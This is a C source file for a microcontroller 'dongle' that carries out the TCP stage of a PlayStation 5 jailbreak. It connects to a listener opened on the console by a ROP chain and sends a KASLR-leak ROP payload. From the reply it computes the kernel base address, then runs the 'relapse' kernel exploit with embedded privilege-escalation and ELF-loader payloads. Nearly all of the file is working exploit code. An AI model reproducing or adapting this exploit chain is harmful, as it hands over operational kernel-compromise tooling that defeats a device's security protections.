/* TCP pivot: connect to the PS5's ROP-opened listener (:9020), deliver the KASLR
 * leak chain, recover kernel base, then run the relapse kernel exploit. Port of
 * exploit.main's TCP stage. Needs hardware. */
#include <string.h>
#include "net.h"
#include "bp_fw.h"
#include "bp_rop.h"
#include "bp_kaslr.h"
#include "bp_relapse.h"
#include "esp_log.h"
#include "lwip/sockets.h"
#include "lwip/inet.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"

static const char *TAG = "pivot";
#define PS5_IP "10.77.0.2"

static int connect_retry(int port, int tries) {
    for (int i = 0; i < tries; i++) {
        int c = socket(AF_INET, SOCK_STREAM, 0);
        if (c < 0) { vTaskDelay(pdMS_TO_TICKS(200)); continue; }
        struct sockaddr_in a = {0};
        a.sin_family = AF_INET;
        a.sin_port = htons(port);
        a.sin_addr.addr = ipaddr_addr(PS5_IP);
        if (connect(c, (struct sockaddr *)&a, sizeof(a)) == 0) return c;
        close(c);
        vTaskDelay(pdMS_TO_TICKS(200));
    }
    return -1;
}

static int recv_exact(int c, uint8_t *buf, size_t len, int timeout_ms) {
    struct timeval tv = {.tv_sec = timeout_ms / 1000, .tv_usec = (timeout_ms % 1000) * 1000};
    setsockopt(c, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    size_t got = 0;
    while (got < len) {
        int n = recv(c, buf + got, len - got, 0);
        if (n <= 0) return -1;
        got += n;
    }
    return (int)got;
}

/* bp_transport adapters over a connected socket. */
static int tr_send(void *ctx, const uint8_t *b, size_t n) {
    return send(*(int *)ctx, b, n, 0);
}
static int tr_recv(void *ctx, uint8_t *b, size_t n, int to) {
    return recv_exact(*(int *)ctx, b, n, to);
}
static void tr_delay(void *ctx, int ms) {
    (void)ctx;
    vTaskDelay(pdMS_TO_TICKS(ms));
}

int tcp_pivot_accept_and_leak(const char *firmware, uint64_t N, uint64_t LC, uint64_t LK) {
    bp_fw_t f;
    if (bp_fw_bind(&f, firmware) != 0) return -1;
    uint64_t BUF = N + f.sn->buf_recv;

    /* Build KASLR leak chain + wrap(). */
    bp_rop r;
    bp_rop_init(&r, &f, N, LC, LK, BUF + 0x50, BP_ROP_DEFAULT_FD);
    bp_kaslr_build(&r, BUF + 0x1000, BUF + 0x40000);
    size_t clen; const uint8_t *chain = bp_rop_build(&r, 0, &clen);
    static uint8_t leakpl[0x600];
    size_t plen = bp_wrap(leakpl, sizeof(leakpl), chain, clen, BUF);
    bp_rop_free(&r);
    if (plen > 0x500) { ESP_LOGE(TAG, "leak payload too large (%u)", (unsigned)plen); return -1; }

    int c = connect_retry(9020, 25);
    if (c < 0) { ESP_LOGE(TAG, "connect :9020 failed"); return -1; }
    send(c, leakpl, plen, 0);
    ESP_LOGI(TAG, "sent KASLR leak (%u B)", (unsigned)plen);

    uint8_t leak[0x1EF];
    if (recv_exact(c, leak, sizeof(leak), 30000) < 0) {
        ESP_LOGE(TAG, "no KASLR leak returned"); close(c); return -1;
    }
    const bp_kernel_t *ko = f.kn;
    if (!ko) { ESP_LOGE(TAG, "no KERNEL offsets for %s", firmware); close(c); return -1; }

    uint16_t msglen = leak[0] | (leak[1] << 8);
    uint64_t kernel_base = 0;
    if (msglen > 0x98 + 0x58) {
        size_t author_start = msglen - 0x98 - 0x58;
        size_t leak_off = author_start + 0xa8;
        if (leak_off + 8 <= sizeof(leak)) {
            uint64_t rtmsg2_ret = bp_rle64(leak + leak_off);
            kernel_base = rtmsg2_ret - ko->rtmsg2_ret;
        }
    }
    if (!kernel_base) { ESP_LOGE(TAG, "KASLR derive failed"); close(c); return -1; }
    ESP_LOGI(TAG, "kernel_base = 0x%llx", (unsigned long long)kernel_base);

    /* Relapse kernel exploit over the same connection. */
    bp_relapse_ctx rc = {0};
    rc.fw = f; rc.N = N; rc.LC = LC; rc.LK_base = LK; rc.kbase = kernel_base;
    rc.payload_dest = BUF + 0x40000 + 0x50;
    rc.kexp = kexp_start;        rc.kexp_len = kexp_end - kexp_start;
    rc.elfldr = elfldr_start;    rc.elfldr_len = elfldr_end - elfldr_start;
    rc.post_esc = post_esc_start; rc.post_esc_len = post_esc_end - post_esc_start;
    rc.post_repair = post_repair_start; rc.post_repair_len = post_repair_end - post_repair_start;
    rc.t.send = tr_send; rc.t.recv_exact = tr_recv; rc.t.delay_ms = tr_delay; rc.t.ctx = &c;

    int rv = bp_relapse_run(&rc);
    close(c);
    if (rv == 0) { ESP_LOGI(TAG, "JAILBREAK OK"); return 0; }
    ESP_LOGW(TAG, "relapse run failed (rv=%d) — kernel_base leaked, chain stopped", rv);
    return rv;
}

void elfldr_server_9021(void) {
    /* After relapse, elfldr runs ON the PS5 and listens on :9021. For a fully
     * standalone dongle this connects out and pushes an embedded homebrew ELF.
     * TODO(port): implement once relapse lands. */
}
